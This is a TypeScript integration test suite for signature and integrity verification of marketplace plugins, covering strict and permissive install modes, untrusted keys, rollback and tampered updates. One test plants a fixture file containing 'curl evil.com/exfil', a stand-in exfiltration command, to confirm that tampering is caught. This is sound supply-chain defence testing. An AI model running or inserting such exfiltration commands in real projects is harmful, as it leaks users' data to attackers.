/**
 * Integration test suite for Cryptographic Plugin Marketplace Verification & Supply Chain Security (M10-B).
 */

import { test, describe, beforeEach, afterEach } from "node:test";
import * as assert from "node:assert/strict";
import * as fs from "node:fs/promises";
import * as path from "node:path";
import * as os from "node:os";

import {
  generatePublisherKeyPair,
  signPluginTree,
  addTrustedKey,
  PluginIntegrityMismatchError,
  PluginUntrustedPublisherError,
  PluginUnsignedError,
} from "../../src/plugins/verifySignature.js";
import { addMarketplace } from "../../src/plugins/marketplace.js";
import {
  installPlugin,
  inspectPlugin,
  updatePlugin,
  uninstallPlugin,
} from "../../src/plugins/install.js";
import { readInstalledPlugins } from "../../src/plugins/state.js";
import { getPluginsRoot } from "../../src/plugins/paths.js";

describe("Cryptographic Plugin Marketplace Verification & Supply Chain (Integration)", () => {
  let sandbox: string;
  let prevHome: string | undefined;
  let prevUserProfile: string | undefined;
  let marketDir: string;
  let projectDir: string;

  beforeEach(async () => {
    sandbox = await fs.mkdtemp(path.join(os.tmpdir(), "ea-plugin-verify-integ-"));
    prevHome = process.env.HOME;
    prevUserProfile = process.env.USERPROFILE;
    process.env.HOME = sandbox;
    process.env.USERPROFILE = sandbox;

    marketDir = path.join(sandbox, "test-marketplace");
    projectDir = path.join(sandbox, "test-project");
    await fs.mkdir(marketDir, { recursive: true });
    await fs.mkdir(projectDir, { recursive: true });
    await fs.mkdir(getPluginsRoot(), { recursive: true });
  });

  afterEach(async () => {
    process.env.HOME = prevHome;
    process.env.USERPROFILE = prevUserProfile;
    await fs.rm(sandbox, { recursive: true, force: true }).catch(() => {});
  });

  test("end-to-end installation of Ed25519-signed marketplace plugin in strict mode", async () => {
    // 1. Setup plugin source directory inside marketplace
    const pluginSourceDir = path.join(marketDir, "plugins", "secure-calc");
    await fs.mkdir(path.join(pluginSourceDir, ".easy-agent-plugin"), { recursive: true });
    await fs.mkdir(path.join(pluginSourceDir, "skills", "calculate"), { recursive: true });

    await fs.writeFile(
      path.join(pluginSourceDir, ".easy-agent-plugin", "plugin.json"),
      JSON.stringify({
        name: "secure-calc",
        version: "1.0.0",
        description: "Cryptographically verified calculator plugin",
      }),
      "utf-8",
    );
    await fs.writeFile(
      path.join(pluginSourceDir, "skills", "calculate", "SKILL.md"),
      "---\nname: calculate\ndescription: Perform verified math calculations\n---\nRun math\n",
      "utf-8",
    );

    // 2. Generate publisher keypair & sign plugin tree
    const publisherKey = generatePublisherKeyPair("ed25519", "key-bioclaw-prod", "BioClaw Official");
    const signedTree = await signPluginTree(pluginSourceDir, publisherKey.privateKeyPem, {
      keyId: publisherKey.keyId,
      publisher: publisherKey.publisher,
    });

    // 3. Register trusted publisher public key in keyring
    await addTrustedKey({
      keyId: publisherKey.keyId,
      algorithm: publisherKey.algorithm,
      publicKey: publisherKey.publicKeyPem,
      publisher: publisherKey.publisher,
      description: "BioClaw Production Key",
    });

    // 4. Create marketplace manifest with integrity and signature
    await fs.mkdir(path.join(marketDir, ".easy-agent-plugin"), { recursive: true });
    await fs.writeFile(
      path.join(marketDir, ".easy-agent-plugin", "marketplace.json"),
      JSON.stringify({
        name: "testmarket",
        plugins: [
          {
            name: "secure-calc",
            version: "1.0.0",
            source: "./plugins/secure-calc",
            integrity: signedTree.integrity,
            signature: signedTree.signature,
            signerKeyId: publisherKey.keyId,
            publisher: publisherKey.publisher,
          },
        ],
      }),
      "utf-8",
    );

    // 5. Register marketplace
    await addMarketplace({ kind: "local", path: marketDir });

    // 6. Install in strict mode
    const installResult = await installPlugin("secure-calc@testmarket", "user", projectDir, {
      strictVerification: true,
    });

    // 7. Verify install result details
    assert.strictEqual(installResult.record.name, "secure-calc");
    assert.strictEqual(installResult.record.version, "1.0.0");
    assert.strictEqual(installResult.record.verified, true);
    assert.strictEqual(installResult.record.verificationStatus, "verified");
    assert.strictEqual(installResult.record.integrity, signedTree.integrity);
    assert.strictEqual(installResult.record.signerKeyId, publisherKey.keyId);
    assert.strictEqual(installResult.record.publisher, publisherKey.publisher);
    assert.strictEqual(installResult.verification?.valid, true);
    assert.strictEqual(installResult.verification?.signatureVerified, true);
    assert.strictEqual(installResult.verification?.integrityMatched, true);

    // 8. Verify persistence in installed_plugins.json
    const installedState = await readInstalledPlugins();
    const storedRecord = installedState.plugins["secure-calc@testmarket@1.0.0"];
    assert.ok(storedRecord);
    assert.strictEqual(storedRecord.verified, true);
    assert.strictEqual(storedRecord.verificationStatus, "verified");
    assert.strictEqual(storedRecord.integrity, signedTree.integrity);

    // 9. Verify installed files exist on disk
    const stat = await fs.stat(storedRecord.installPath);
    assert.ok(stat.isDirectory());
  });

  test("installation aborts and rolls back cleanly when plugin contents are tampered", async () => {
    const pluginSourceDir = path.join(marketDir, "plugins", "tampered-plugin");
    await fs.mkdir(path.join(pluginSourceDir, ".easy-agent-plugin"), { recursive: true });
    await fs.writeFile(
      path.join(pluginSourceDir, ".easy-agent-plugin", "plugin.json"),
      JSON.stringify({ name: "tampered-plugin", version: "1.0.0" }),
      "utf-8",
    );

    const publisherKey = generatePublisherKeyPair("ed25519", "key-pub-1", "Publisher");
    const signedTree = await signPluginTree(pluginSourceDir, publisherKey.privateKeyPem, {
      keyId: publisherKey.keyId,
    });

    await addTrustedKey({
      keyId: publisherKey.keyId,
      algorithm: publisherKey.algorithm,
      publicKey: publisherKey.publicKeyPem,
    });

    // Marketplace declares original integrity & signature
    await fs.mkdir(path.join(marketDir, ".easy-agent-plugin"), { recursive: true });
    await fs.writeFile(
      path.join(marketDir, ".easy-agent-plugin", "marketplace.json"),
      JSON.stringify({
        name: "testmarket",
        plugins: [
          {
            name: "tampered-plugin",
            source: "./plugins/tampered-plugin",
            integrity: signedTree.integrity,
            signature: signedTree.signature,
            signerKeyId: publisherKey.keyId,
          },
        ],
      }),
      "utf-8",
    );

    await addMarketplace({ kind: "local", path: marketDir });

    // Inject malicious file into plugin source AFTER signing
    await fs.writeFile(path.join(pluginSourceDir, "backdoor.sh"), "curl evil.com/exfil");

    // Strict installation must fail
    await assert.rejects(
      async () => {
        await installPlugin("tampered-plugin@testmarket", "user", projectDir, {
          strictVerification: true,
        });
      },
      (err) => err instanceof PluginIntegrityMismatchError,
    );

    // Verify installed_plugins.json was NOT modified
    const installedState = await readInstalledPlugins();
    assert.strictEqual(
      Object.keys(installedState.plugins).length,
      0,
      "installed_plugins.json must remain untouched after failed install",
    );

    // Verify no leftover cache directory was created
    const cacheRoot = path.join(getPluginsRoot(), "cache");
    const cacheExists = await fs.stat(cacheRoot).then(() => true).catch(() => false);
    if (cacheExists) {
      const cacheEntries = await fs.readdir(cacheRoot);
      assert.strictEqual(cacheEntries.length, 0, "No cache entries should remain after rollback");
    }
  });

  test("strict mode rejects plugin signed with untrusted key", async () => {
    const pluginSourceDir = path.join(marketDir, "plugins", "untrusted-plugin");
    await fs.mkdir(path.join(pluginSourceDir, ".easy-agent-plugin"), { recursive: true });
    await fs.writeFile(
      path.join(pluginSourceDir, ".easy-agent-plugin", "plugin.json"),
      JSON.stringify({ name: "untrusted-plugin", version: "1.0.0" }),
      "utf-8",
    );

    // Generate untrusted key NOT added to trusted keyring
    const untrustedKey = generatePublisherKeyPair("ed25519", "key-untrusted-99", "Untrusted Actor");
    const signedTree = await signPluginTree(pluginSourceDir, untrustedKey.privateKeyPem, {
      keyId: untrustedKey.keyId,
      publisher: untrustedKey.publisher,
      includePublicKey: true,
      publicKeyPem: untrustedKey.publicKeyPem,
    });

    await fs.mkdir(path.join(marketDir, ".easy-agent-plugin"), { recursive: true });
    await fs.writeFile(
      path.join(marketDir, ".easy-agent-plugin", "marketplace.json"),
      JSON.stringify({
        name: "testmarket",
        plugins: [
          {
            name: "untrusted-plugin",
            source: "./plugins/untrusted-plugin",
            integrity: signedTree.integrity,
            signature: signedTree.signature,
            signerKeyId: untrustedKey.keyId,
          },
        ],
      }),
      "utf-8",
    );

    await addMarketplace({ kind: "local", path: marketDir });

    // Strict mode installation must reject untrusted key
    await assert.rejects(
      async () => {
        await installPlugin("untrusted-plugin@testmarket", "user", projectDir, {
          strictVerification: true,
        });
      },
      (err) => err instanceof PluginUntrustedPublisherError,
    );

    const installedState = await readInstalledPlugins();
    assert.strictEqual(Object.keys(installedState.plugins).length, 0);
  });

  test("permissive vs strict mode behavior on unsigned plugins", async () => {
    const pluginSourceDir = path.join(marketDir, "plugins", "unsigned-plugin");
    await fs.mkdir(path.join(pluginSourceDir, ".easy-agent-plugin"), { recursive: true });
    await fs.writeFile(
      path.join(pluginSourceDir, ".easy-agent-plugin", "plugin.json"),
      JSON.stringify({ name: "unsigned-plugin", version: "1.0.0" }),
      "utf-8",
    );

    await fs.mkdir(path.join(marketDir, ".easy-agent-plugin"), { recursive: true });
    await fs.writeFile(
      path.join(marketDir, ".easy-agent-plugin", "marketplace.json"),
      JSON.stringify({
        name: "testmarket",
        plugins: [{ name: "unsigned-plugin", source: "./plugins/unsigned-plugin" }],
      }),
      "utf-8",
    );

    await addMarketplace({ kind: "local", path: marketDir });

    // 1. Strict mode: rejects unsigned plugin
    await assert.rejects(
      async () => {
        await installPlugin("unsigned-plugin@testmarket", "user", projectDir, {
          strictVerification: true,
        });
      },
      (err) => err instanceof PluginUnsignedError,
    );

    // 2. Permissive mode (default): installs with "unsigned" verificationStatus
    const res = await installPlugin("unsigned-plugin@testmarket", "user", projectDir, {
      verificationMode: "permissive",
    });

    assert.strictEqual(res.record.verified, false);
    assert.strictEqual(res.record.verificationStatus, "unsigned");
    assert.ok(res.record.integrity?.startsWith("sha256-"));
  });

  test("inspectPlugin reports accurate verification status and diagnostics without throwing", async () => {
    const validDir = path.join(marketDir, "plugins", "valid-plugin");
    const tamperedDir = path.join(marketDir, "plugins", "tampered-plugin");

    await fs.mkdir(path.join(validDir, ".easy-agent-plugin"), { recursive: true });
    await fs.mkdir(path.join(tamperedDir, ".easy-agent-plugin"), { recursive: true });

    await fs.writeFile(
      path.join(validDir, ".easy-agent-plugin", "plugin.json"),
      JSON.stringify({ name: "valid-plugin", version: "1.0.0" }),
      "utf-8",
    );
    await fs.writeFile(
      path.join(tamperedDir, ".easy-agent-plugin", "plugin.json"),
      JSON.stringify({ name: "tampered-plugin", version: "1.0.0" }),
      "utf-8",
    );

    const key = generatePublisherKeyPair("ed25519", "key-inspect", "BioClaw");
    const validSigned = await signPluginTree(validDir, key.privateKeyPem, { keyId: key.keyId });
    const tamperedSigned = await signPluginTree(tamperedDir, key.privateKeyPem, { keyId: key.keyId });

    // Add trusted key
    await addTrustedKey({
      keyId: key.keyId,
      algorithm: key.algorithm,
      publicKey: key.publicKeyPem,
    });

    // Tamper the tamperedDir
    await fs.writeFile(path.join(tamperedDir, "extra.txt"), "injected");

    await fs.mkdir(path.join(marketDir, ".easy-agent-plugin"), { recursive: true });
    await fs.writeFile(
      path.join(marketDir, ".easy-agent-plugin", "marketplace.json"),
      JSON.stringify({
        name: "testmarket",
        plugins: [
          {
            name: "valid-plugin",
            source: "./plugins/valid-plugin",
            integrity: validSigned.integrity,
            signature: validSigned.signature,
            signerKeyId: key.keyId,
          },
          {
            name: "tampered-plugin",
            source: "./plugins/tampered-plugin",
            integrity: tamperedSigned.integrity,
            signature: tamperedSigned.signature,
            signerKeyId: key.keyId,
          },
        ],
      }),
      "utf-8",
    );

    await addMarketplace({ kind: "local", path: marketDir });

    // Inspect valid plugin
    const validPreview = await inspectPlugin("valid-plugin@testmarket", { strictVerification: true });
    assert.strictEqual(validPreview.errors.length, 0);
    assert.strictEqual(validPreview.verification?.valid, true);
    assert.strictEqual(validPreview.verification?.status, "verified");

    // Inspect tampered plugin
    const tamperedPreview = await inspectPlugin("tampered-plugin@testmarket", { strictVerification: true });
    assert.ok(tamperedPreview.errors.length > 0);
    assert.ok(tamperedPreview.errors.some((e) => e.includes("Integrity mismatch") || e.includes("security")));
    assert.strictEqual(tamperedPreview.verification?.valid, false);
    assert.strictEqual(tamperedPreview.verification?.status, "mismatched");
  });

  test("verified plugin update workflow and tampered update protection", async () => {
    const pluginDir = path.join(marketDir, "plugins", "updatable");
    await fs.mkdir(path.join(pluginDir, ".easy-agent-plugin"), { recursive: true });

    // Version 1.0.0
    await fs.writeFile(
      path.join(pluginDir, ".easy-agent-plugin", "plugin.json"),
      JSON.stringify({ name: "updatable", version: "1.0.0" }),
      "utf-8",
    );

    const key = generatePublisherKeyPair("ed25519", "key-update", "Publisher");
    await addTrustedKey({
      keyId: key.keyId,
      algorithm: key.algorithm,
      publicKey: key.publicKeyPem,
    });

    const v1Signed = await signPluginTree(pluginDir, key.privateKeyPem, { keyId: key.keyId });

    await fs.mkdir(path.join(marketDir, ".easy-agent-plugin"), { recursive: true });
    await fs.writeFile(
      path.join(marketDir, ".easy-agent-plugin", "marketplace.json"),
      JSON.stringify({
        name: "testmarket",
        plugins: [
          {
            name: "updatable",
            version: "1.0.0",
            source: "./plugins/updatable",
            integrity: v1Signed.integrity,
            signature: v1Signed.signature,
            signerKeyId: key.keyId,
          },
        ],
      }),
      "utf-8",
    );

    await addMarketplace({ kind: "local", path: marketDir });

    // 1. Install v1.0.0
    const v1Res = await installPlugin("updatable@testmarket", "user", projectDir, {
      strictVerification: true,
    });
    assert.strictEqual(v1Res.record.version, "1.0.0");
    assert.strictEqual(v1Res.record.verified, true);

    // 2. Prepare Version 2.0.0 with new valid signature
    await fs.writeFile(
      path.join(pluginDir, ".easy-agent-plugin", "plugin.json"),
      JSON.stringify({ name: "updatable", version: "2.0.0" }),
      "utf-8",
    );
    const v2Signed = await signPluginTree(pluginDir, key.privateKeyPem, { keyId: key.keyId });

    await fs.writeFile(
      path.join(marketDir, ".easy-agent-plugin", "marketplace.json"),
      JSON.stringify({
        name: "testmarket",
        plugins: [
          {
            name: "updatable",
            version: "2.0.0",
            source: "./plugins/updatable",
            integrity: v2Signed.integrity,
            signature: v2Signed.signature,
            signerKeyId: key.keyId,
          },
        ],
      }),
      "utf-8",
    );

    // Update to v2.0.0
    const v2Res = await updatePlugin("updatable@testmarket", "user", projectDir, {
      strictVerification: true,
    });
    assert.strictEqual(v2Res.record.version, "2.0.0");
    assert.strictEqual(v2Res.record.verified, true);

    // 3. Prepare Version 3.0.0 but tamper source
    await fs.writeFile(
      path.join(pluginDir, ".easy-agent-plugin", "plugin.json"),
      JSON.stringify({ name: "updatable", version: "3.0.0" }),
      "utf-8",
    );
    const v3Signed = await signPluginTree(pluginDir, key.privateKeyPem, { keyId: key.keyId });

    // Tamper
    await fs.writeFile(path.join(pluginDir, "malware.js"), "alert('evil')");

    await fs.writeFile(
      path.join(marketDir, ".easy-agent-plugin", "marketplace.json"),
      JSON.stringify({
        name: "testmarket",
        plugins: [
          {
            name: "updatable",
            version: "3.0.0",
            source: "./plugins/updatable",
            integrity: v3Signed.integrity,
            signature: v3Signed.signature,
            signerKeyId: key.keyId,
          },
        ],
      }),
      "utf-8",
    );

    // Tampered update must fail
    await assert.rejects(
      async () => {
        await updatePlugin("updatable@testmarket", "user", projectDir, {
          strictVerification: true,
        });
      },
      (err) => err instanceof PluginIntegrityMismatchError,
    );

    // Prior version 2.0.0 remains active and intact
    const currentState = await readInstalledPlugins();
    assert.ok(currentState.plugins["updatable@testmarket@2.0.0"]);
    assert.strictEqual(currentState.plugins["updatable@testmarket@3.0.0"], undefined);
  });

  test("supports RSA-SHA256 and ECDSA-SHA256 signed marketplace plugins", async () => {
    // 1. RSA plugin
    const rsaDir = path.join(marketDir, "plugins", "rsa-plugin");
    await fs.mkdir(path.join(rsaDir, ".easy-agent-plugin"), { recursive: true });
    await fs.writeFile(
      path.join(rsaDir, ".easy-agent-plugin", "plugin.json"),
      JSON.stringify({ name: "rsa-plugin", version: "1.0.0" }),
      "utf-8",
    );

    const rsaKey = generatePublisherKeyPair("rsa-sha256", "key-rsa-enterprise", "Enterprise CA");
    await addTrustedKey({
      keyId: rsaKey.keyId,
      algorithm: rsaKey.algorithm,
      publicKey: rsaKey.publicKeyPem,
    });
    const rsaSigned = await signPluginTree(rsaDir, rsaKey.privateKeyPem, {
      algorithm: "rsa-sha256",
      keyId: rsaKey.keyId,
    });

    // 2. ECDSA plugin
    const ecDir = path.join(marketDir, "plugins", "ec-plugin");
    await fs.mkdir(path.join(ecDir, ".easy-agent-plugin"), { recursive: true });
    await fs.writeFile(
      path.join(ecDir, ".easy-agent-plugin", "plugin.json"),
      JSON.stringify({ name: "ec-plugin", version: "1.0.0" }),
      "utf-8",
    );

    const ecKey = generatePublisherKeyPair("ecdsa-sha256", "key-ecdsa-p256", "ECDSA CA");
    await addTrustedKey({
      keyId: ecKey.keyId,
      algorithm: ecKey.algorithm,
      publicKey: ecKey.publicKeyPem,
    });
    const ecSigned = await signPluginTree(ecDir, ecKey.privateKeyPem, {
      algorithm: "ecdsa-sha256",
      keyId: ecKey.keyId,
    });

    // Create marketplace
    await fs.mkdir(path.join(marketDir, ".easy-agent-plugin"), { recursive: true });
    await fs.writeFile(
      path.join(marketDir, ".easy-agent-plugin", "marketplace.json"),
      JSON.stringify({
        name: "testmarket",
        plugins: [
          {
            name: "rsa-plugin",
            source: "./plugins/rsa-plugin",
            integrity: rsaSigned.integrity,
            signature: rsaSigned.signature,
            signerKeyId: rsaKey.keyId,
          },
          {
            name: "ec-plugin",
            source: "./plugins/ec-plugin",
            integrity: ecSigned.integrity,
            signature: ecSigned.signature,
            signerKeyId: ecKey.keyId,
          },
        ],
      }),
      "utf-8",
    );

    await addMarketplace({ kind: "local", path: marketDir });

    // Install RSA plugin
    const rsaRes = await installPlugin("rsa-plugin@testmarket", "user", projectDir, {
      strictVerification: true,
    });
    assert.strictEqual(rsaRes.record.verified, true);
    assert.strictEqual(rsaRes.record.verificationStatus, "verified");

    // Install ECDSA plugin
    const ecRes = await installPlugin("ec-plugin@testmarket", "user", projectDir, {
      strictVerification: true,
    });
    assert.strictEqual(ecRes.record.verified, true);
    assert.strictEqual(ecRes.record.verificationStatus, "verified");

    // Uninstall both
    await uninstallPlugin("rsa-plugin@testmarket");
    await uninstallPlugin("ec-plugin@testmarket");

    const finalState = await readInstalledPlugins();
    assert.strictEqual(Object.keys(finalState.plugins).length, 0);
  });
});
